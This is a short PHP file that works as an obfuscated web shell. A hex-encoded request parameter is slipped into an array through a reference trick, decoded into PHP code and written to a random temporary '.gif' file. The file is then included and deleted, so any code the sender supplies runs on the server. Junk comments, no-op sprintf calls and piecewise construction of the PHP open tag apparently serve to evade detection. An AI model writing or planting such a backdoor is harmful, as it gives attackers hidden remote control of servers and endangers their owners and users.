<?php
function filterStr($hex)
{
    $str = chr(hexdec('3f')) . chr(hexdec('70')) . 'h';
    $str .= "p" . "\n";
    for ($i = 0; $i < strlen($hex) - 1; $i += 2)
        $str .= chr(hexdec($hex[$i] . $hex[$i + 1]));
    return $str . "?";
}
function randomGifFile()
{
    $string_table = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ1234567890';
    $tmp = '';
    // UY9NICg2PelObe75XJfy
    for ($i = 0; $i < 6; $i++) {
        $tmp .= $string_table[rand(0, 62 - 1)];
    }
    return sys_get_temp_dir() . "/" . $tmp;
}
if (!isset($_GET["id"]) || !isset($_POST["ftp"])) {
    die;
}
// UY9NICg2PelObe75XJfy
$a = array(1 => "userName");
$b =& $a[1];
$c = $a;
// gpasda
$c[$_GET["id"]] = $_POST["ftp"];
$fileName = randomGifFile() . ".gif";
file_put_contents($fileName, "" . chr(hexdec('3c')) . filterStr($a[1]) . ">");
sprintf("hello world%s","1");sprintf("hello world%s","2");sprintf("hello world%s","3");
if (file_exists($fileName)) {
    require_once /*file hhh*/$fileName;
}
// UY9NICg2PelObe75XJfy
@unlink($fileName);
echo(md5("0cabcd!@#A."));die;  
?>